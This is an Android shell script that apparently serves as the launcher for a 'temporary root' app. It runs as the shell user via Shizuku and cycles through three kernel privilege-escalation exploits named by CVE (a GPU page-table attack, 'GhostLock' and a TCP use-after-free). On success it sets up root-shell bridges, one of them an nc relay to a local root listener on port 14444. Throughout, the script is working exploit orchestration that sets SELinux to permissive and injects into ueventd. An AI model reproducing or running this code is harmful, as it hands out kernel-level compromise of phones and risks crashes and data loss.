#!/system/bin/sh
# =============================================================================
# UAR Temporary Root Helper -- Shizuku (shell, UID 2000, seccomp_filters=0)
# 由 App 通过 Shizuku.newProcess 以 shell 身份启动
# 参数: $1=libdir(nativeLibraryDir) $2=workdir(/data/local/tmp) $3=max attempts
#       $4=method: gpu (默认, CVE-2025-21479 GPU exploit) | ghost (CVE-2026-43499 GhostLock)
#                  | uar (CVE-2026-143204 TCP OOO UAF / RebirthRoot 移植)
# =============================================================================
LIBDIR="$1"
WORK="${2:-/data/local/tmp}"
MAX="${3:-200}"
METHOD="${4:-gpu}"
LOG="$WORK/uar_root.log"
STATUS="/sdcard/UAR_STATUS.txt"
FLAG1="$WORK/UAR_ROOT_OK"
FLAG2="/sdcard/UAR_ROOT_OK"
BOOTFILE="/sdcard/UAR_ROOT_BOOTID.txt"
CUR_BOOT=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null | tr -d '\r\n')

exec >>"$LOG" 2>&1

# ---- 自检模式: 存在 /data/local/tmp/uar_selftest 时仅验证 shell 域身份后退出 ----
if [ -f "$WORK/uar_selftest" ]; then
  echo "=== SELFTEST (Shizuku shell) ==="
  echo "uid: $(id)"
  echo "context: $(cat /proc/self/attr/current 2>/dev/null)"
  echo "seccomp: $(grep -i seccomp /proc/self/status | tr '\n' ' ')"
  echo "SELFTEST_OK context=$(cat /proc/self/attr/current 2>/dev/null) uid=$(id -u) seccomp=$(grep -i '^Seccomp:' /proc/self/status)" > /sdcard/UAR_SELFTEST.txt
  echo "SELFTEST_OK $(date)" > "$STATUS"
  exit 0
fi

echo ""
echo "=== UAR Temporary Root Helper (method=$METHOD, shizuku shell) $(date) ==="
echo "id: $(id)"
echo "context: $(cat /proc/self/attr/current 2>/dev/null)"
echo "seccomp: $(grep -i seccomp /proc/self/status | tr '\n' ' ')"
echo "libdir: $LIBDIR"
echo "workdir: $WORK"

# ---- 已命中过（仅同一启动周期有效）则直接复用结果，不再重跑 exploit ----
if [ -f "$FLAG1" ] || [ -f "$FLAG2" ]; then
  OLD_BOOT=$(cat "$BOOTFILE" 2>/dev/null | tr -d '\r\n')
  if [ -n "$CUR_BOOT" ] && [ "$OLD_BOOT" = "$CUR_BOOT" ]; then
    echo ""
    echo "=== ALREADY ROOTED (same boot) $(date) ==="
    echo "root id: $(cat /sdcard/UAR_ROOT_ID.txt 2>/dev/null)"
    echo "SUCCESS (already) $(date)" > "$STATUS"
    exit 0
  fi
  echo "stale root flags from a previous boot detected, cleaning..."
fi

# 清旧标志
rm -f "$FLAG1" "$FLAG2" "$BOOTFILE" "$STATUS" /sdcard/UAR_ROOT_ID.txt /sdcard/UAR_ROOT_DATE.txt 2>/dev/null
echo "RUNNING ($METHOD, shizuku shell) $(date)" > "$STATUS"

# =============================================================================
# GhostLock 通道 (CVE-2026-43499): 通过 GhostLock 内核提权得到 uid=0
#   - 每次点击内部自动重试：ghostlock 正常退出(无 root)则立即重试；手机重启则本次失败
#   - 成功后建立 /data/local/tmp/uar_rootme 桥接脚本，把命令转发给 GhostLock root 守护进程
# =============================================================================
write_root_bridge() {
cat > "$ROOTME" <<'BRIDGE_EOF'
#!/system/bin/sh
HB=/data/local/tmp/gl_root_active
[ -f "$HB" ] || exit 1
CUR=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null | tr -d '\r\n')
ACT=$(cat "$HB" 2>/dev/null | tr -d '\r\n')
[ -n "$CUR" ] && [ "$CUR" = "$ACT" ] || exit 1
CMD=$(cat)
[ -n "$CMD" ] || exit 0
LOCK=/data/local/tmp/uar_root_lock
i=0
while ! mkdir "$LOCK" 2>/dev/null; do
  i=$((i+1))
  [ "$i" -ge 80 ] && exit 124
  sleep 0.25
done
trap 'rmdir "$LOCK" 2>/dev/null' EXIT
rm -f /data/local/tmp/gl_out.txt /data/local/tmp/gl_cmd.sh /data/local/tmp/uar_cmd.tmp 2>/dev/null
printf '%s\n' "$CMD" > /data/local/tmp/uar_cmd.tmp 2>/dev/null || exit 1
chmod 666 /data/local/tmp/uar_cmd.tmp 2>/dev/null
mv /data/local/tmp/uar_cmd.tmp /data/local/tmp/gl_cmd.sh 2>/dev/null || exit 1
i=0
while [ "$i" -lt 100 ]; do
  if [ -f /data/local/tmp/gl_out.txt ] && grep -q '^__DONE rc=' /data/local/tmp/gl_out.txt 2>/dev/null; then
    grep -v '^__DONE rc=' /data/local/tmp/gl_out.txt 2>/dev/null
    exit 0
  fi
  sleep 0.2
  i=$((i+1))
done
exit 124
BRIDGE_EOF
chmod 755 "$ROOTME" 2>/dev/null
}

# UAR (CVE-2026-143204) 桥接：把 stdin 命令经 nc 转发给 root_payload 的 root shell (127.0.0.1:14444)
write_uar_bridge() {
cat > "$ROOTME" <<'UAR_BRIDGE_EOF'
#!/system/bin/sh
HB=/data/local/tmp/uar_root_active
[ -f "$HB" ] || exit 1
CUR=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null | tr -d '\r\n')
ACT=$(cat "$HB" 2>/dev/null | tr -d '\r\n')
[ -n "$CUR" ] && [ "$CUR" = "$ACT" ] || exit 1
CMD=$(cat)
[ -n "$CMD" ] || exit 0
printf '%s\nexit\n' "$CMD" | timeout 12 /system/bin/nc -q 2 127.0.0.1 14444
UAR_BRIDGE_EOF
chmod 755 "$ROOTME" 2>/dev/null
}

if [ "$METHOD" = "ghost" ]; then
  ROOTME="$WORK/uar_rootme"
  GLDIR="$WORK/gl"
  GLBIN="$GLDIR/ghostlock"
  GLPROF="$GLDIR/profile.bin"
  GL_ROOT_LOG="/data/local/tmp/gl_root.log"
  mkdir -p "$GLDIR"
  cp -f "$LIBDIR/libghostlock.so" "$GLBIN" || echo "cp ghostlock failed"
  cp -f "$LIBDIR/libghostprofile.so" "$GLPROF" || echo "cp ghost profile failed"
  chmod 755 "$GLBIN" 2>/dev/null
  if [ ! -x "$GLBIN" ] || [ ! -f "$GLPROF" ]; then
    echo "GHOSTLOCK_BINARY_MISSING"
    echo "FAILED ghostlock binary/profile missing" > "$STATUS"
    exit 1
  fi
  rm -f "$ROOTME" "$WORK/gl_root_active" "$GL_ROOT_LOG" "$WORK/gl_out.txt" "$WORK/gl_cmd.sh" "$WORK/gl_cmd.run" 2>/dev/null

  GMAX=20
  g=0
  while [ "$g" -lt "$GMAX" ]; do
    g=$((g+1))
    echo "--- ghost attempt $g/$GMAX $(date +%H:%M:%S) ---"
    echo "RUNNING ghostlock attempt $g/$GMAX $(date +%H:%M:%S)" > "$STATUS"

    # 唤醒 + 常亮（保持前台/无锁屏，减少负载干扰）
    input keyevent KEYCODE_WAKEUP 2>/dev/null
    svc power stayon true 2>/dev/null
    rm -f "$GL_ROOT_LOG" "$WORK/gl_out.txt" "$WORK/gl_cmd.sh" "$WORK/gl_cmd.run" 2>/dev/null

    GOUT="$GLDIR/attempt.log"
    ( cd "$GLDIR" && exec "$GLBIN" --load-prebuilt-profile "$GLPROF" ) >"$GOUT" 2>&1 &
    GPID=$!
    HIT=0
    t=0
    while [ "$t" -lt 240 ]; do
      if [ -f "$GL_ROOT_LOG" ] && grep -q "root script start uid=0" "$GL_ROOT_LOG" 2>/dev/null; then
        HIT=1
        break
      fi
      if ! kill -0 "$GPID" 2>/dev/null; then
        if [ -f "$GL_ROOT_LOG" ] && grep -q "root script start uid=0" "$GL_ROOT_LOG" 2>/dev/null; then
          HIT=1
        fi
        break
      fi
      sleep 0.5
      t=$((t+1))
    done
    kill "$GPID" 2>/dev/null
    tail -4 "$GOUT" 2>/dev/null

    if [ "$HIT" = "1" ]; then
      echo "=== GHOSTLOCK HIT at attempt $g $(date +%H:%M:%S) ==="
      # 等待 GhostLock 内置 root 守护进程就绪并建立 uar_rootme 桥接
      write_root_bridge
      echo "$CUR_BOOT" > "$WORK/gl_root_active"
      chmod 666 "$WORK/gl_root_active" 2>/dev/null
      RID=""
      t=0
      while [ "$t" -lt 25 ]; do
        RID=$(echo id | "$ROOTME" 2>/dev/null)
        case "$RID" in *uid=0*) break ;; esac
        RID=""
        sleep 0.4
        t=$((t+1))
      done
      if [ -z "$RID" ]; then
        echo "ghost root bridge not ready, retrying..."
        rm -f "$WORK/gl_root_active" "$ROOTME" 2>/dev/null
        continue
      fi
      echo "root id: $RID"
      echo ok > "$FLAG1"
      echo ok > "$FLAG2"
      echo "$RID" > /sdcard/UAR_ROOT_ID.txt
      date > /sdcard/UAR_ROOT_DATE.txt
      echo "$CUR_BOOT" > "$BOOTFILE"
      chmod 666 "$FLAG1" "$FLAG2" /sdcard/UAR_ROOT_ID.txt /sdcard/UAR_ROOT_DATE.txt "$BOOTFILE" 2>/dev/null
      echo "SUCCESS ghostlock attempt=$g" > "$STATUS"
      echo "=== SUCCESS ghostlock attempt=$g $(date) ==="
      exit 0
    fi
    echo "ghost attempt $g failed (device alive), retrying..."
    sleep 1
  done

  echo "=== FAILED after $GMAX ghost attempts $(date) ==="
  echo "FAILED after $GMAX ghost attempts" > "$STATUS"
  exit 1
fi

# =============================================================================
# UAR 通道 (CVE-2026-143204): TCP OOO UAF -> cap_effective + selinux permissive
#   -> ptrace 注入 ueventd 执行 root_payload (127.0.0.1:14444 root shell)
#   - 每次点击仅一次尝试(exploit 内部含 256 次 race，不跨 boot 重试)
#   - 失败多数为内核 panic 重启(计为失败)；少数停在 quarantine 时提示重启后再试
#   - 成功后建立 /data/local/tmp/uar_rootme 桥接(nc 转发)，boot_id 心跳防重启误判
# =============================================================================
if [ "$METHOD" = "uar" ]; then
  ROOTME="$WORK/uar_rootme"
  USTAGE="$WORK/uar_stage"
  UPAY="$WORK/root_payload"
  ULOG="$WORK/uar.log"
  UFLAG="$WORK/ROOTED_FLAG"
  UACT="$WORK/uar_root_active"
  mkdir -p "$WORK"
  cp -f "$LIBDIR/libuar_stage.so" "$USTAGE" || echo "cp uar stage failed"
  cp -f "$LIBDIR/libuar_payload.so" "$UPAY" || echo "cp root_payload failed"
  chmod 755 "$USTAGE" "$UPAY" 2>/dev/null
  if [ ! -x "$USTAGE" ] || [ ! -x "$UPAY" ]; then
    echo "UAR_BINARY_MISSING"
    echo "FAILED uar binary missing" > "$STATUS"
    exit 1
  fi
  rm -f "$ROOTME" "$UACT" "$ULOG" "$UFLAG" 2>/dev/null

  echo "RUNNING uar attempt 1/1 $(date +%H:%M:%S)" > "$STATUS"
  input keyevent KEYCODE_WAKEUP 2>/dev/null
  svc power stayon true 2>/dev/null

  ( cd "$WORK" && REBIRTH_PASSES=8 REBIRTH_EXIT_ON_FAIL=1 exec "$USTAGE" ) > "$ULOG" 2>&1 < /dev/null &
  UPID=$!
  HIT=0
  t=0
  while [ "$t" -lt 240 ]; do
    if [ -f "$UFLAG" ]; then
      HIT=1
      break
    fi
    if grep -qE "STEP_ALL_FAILED|QUARANTINE|STAGEA_INVALID|PWN_FAILED|STEP non-hazardous success|STAGEA_POST_FAILED" "$ULOG" 2>/dev/null; then
      break
    fi
    if ! kill -0 "$UPID" 2>/dev/null; then
      [ -f "$UFLAG" ] && HIT=1
      break
    fi
    sleep 0.5
    t=$((t+1))
  done

  if [ "$HIT" = "1" ]; then
    echo "ROOTED_FLAG present at $(date +%H:%M:%S): $(tr '\n' ' ' < "$UFLAG" 2>/dev/null)"
    w=0
    while [ "$w" -lt 50 ]; do
      grep -q "listen=ok" "$UFLAG" 2>/dev/null && break
      sleep 0.2
      w=$((w+1))
    done
    write_uar_bridge
    echo "$CUR_BOOT" > "$UACT"
    chmod 666 "$UACT" 2>/dev/null
    RID=""
    t=0
    while [ "$t" -lt 40 ]; do
      RID=$(echo id | "$ROOTME" 2>/dev/null)
      case "$RID" in *uid=0*) break ;; esac
      RID=""
      sleep 0.3
      t=$((t+1))
    done
    if [ -n "$RID" ]; then
      echo "root id: $RID"
      echo ok > "$FLAG1"
      echo ok > "$FLAG2"
      echo "$RID" > /sdcard/UAR_ROOT_ID.txt
      date > /sdcard/UAR_ROOT_DATE.txt
      echo "$CUR_BOOT" > "$BOOTFILE"
      chmod 666 "$FLAG1" "$FLAG2" /sdcard/UAR_ROOT_ID.txt /sdcard/UAR_ROOT_DATE.txt "$BOOTFILE" 2>/dev/null
      echo "SUCCESS uar attempt=1" > "$STATUS"
      echo "=== SUCCESS uar $(date) ==="
      # 注意: 成功时切勿 kill 掉 exploit 进程(pwn_stage)，其退出清理会触发内核 panic；
      # 保持其休眠即可(输出已重定向到 uar.log)，设备重启后自动清理。
      exit 0
    fi
    echo "uar root bridge not ready (listener/root shell unavailable)"
    rm -f "$UACT" "$ROOTME" 2>/dev/null
  fi

  echo "--- uar tail ---"
  kill -9 "$UPID" 2>/dev/null
  sleep 0.2
  tail -6 "$ULOG" 2>/dev/null | cut -c1-200
  echo "FAILED uar attempt (single shot; reboot device before next try)" > "$STATUS"
  echo "=== FAILED uar $(date) ==="
  exit 1
fi

# =============================================================================
# 原 GPU 方案 (CVE-2025-21479): GPU R/W -> patch __arm64_sys_vhangup -> rootme
# =============================================================================
EXP="$WORK/uar_exploit"
ROOTME="$WORK/uar_rootme"
cp -f "$LIBDIR/libexploit.so" "$EXP" || echo "cp exploit failed"
cp -f "$LIBDIR/librootme.so" "$ROOTME" || echo "cp rootme failed"
chmod 755 "$EXP" "$ROOTME" 2>/dev/null
ls -l "$EXP" "$ROOTME"

ROOT_CMD_VAL="echo ok > $FLAG1; echo ok > $FLAG2; id > /sdcard/UAR_ROOT_ID.txt; date > /sdcard/UAR_ROOT_DATE.txt"

i=0
while [ "$i" -lt "$MAX" ]; do
  i=$((i+1))
  echo "--- attempt $i/$MAX $(date +%H:%M:%S) ---"
  echo "RUNNING attempt $i/$MAX $(date +%H:%M:%S)" > "$STATUS"

  # 唤醒 + 常亮（GPU 堆喷需屏幕亮且图形活跃）
  input keyevent KEYCODE_WAKEUP 2>/dev/null
  svc power stayon true 2>/dev/null
  screenrecord --time-limit 2 "$WORK/.uar_w.mp4" >/dev/null 2>&1 &
  sleep 1

  # exploit 打穿 GPU 页表后 patch vhangup; ROOT_CMD 在 root 上下文执行
  OUT=$(ROOT_CMD="$ROOT_CMD_VAL" timeout 110 "$EXP" 2>&1)
  echo "$OUT" | grep -E "GPU R/W ready|patched|uid=0|exhausted|stext|signal|ROOT_CMD" | head -10

  if [ -f "$FLAG1" ] || [ -f "$FLAG2" ]; then
    echo "=== SUCCESS at attempt $i $(date) ==="
    echo "$CUR_BOOT" > "$BOOTFILE"
    echo "root id: $(cat /sdcard/UAR_ROOT_ID.txt 2>/dev/null)"
    echo "id via rootme:"
    echo "id" | "$ROOTME" 2>&1 | head -5
    echo "SUCCESS attempt=$i" > "$STATUS"
    exit 0
  fi
  echo "attempt $i failed, retrying..."
  sleep 1
done

echo "=== FAILED after $MAX attempts $(date) ==="
echo "FAILED after $MAX attempts (device may reboot on panic)" > "$STATUS"
exit 1
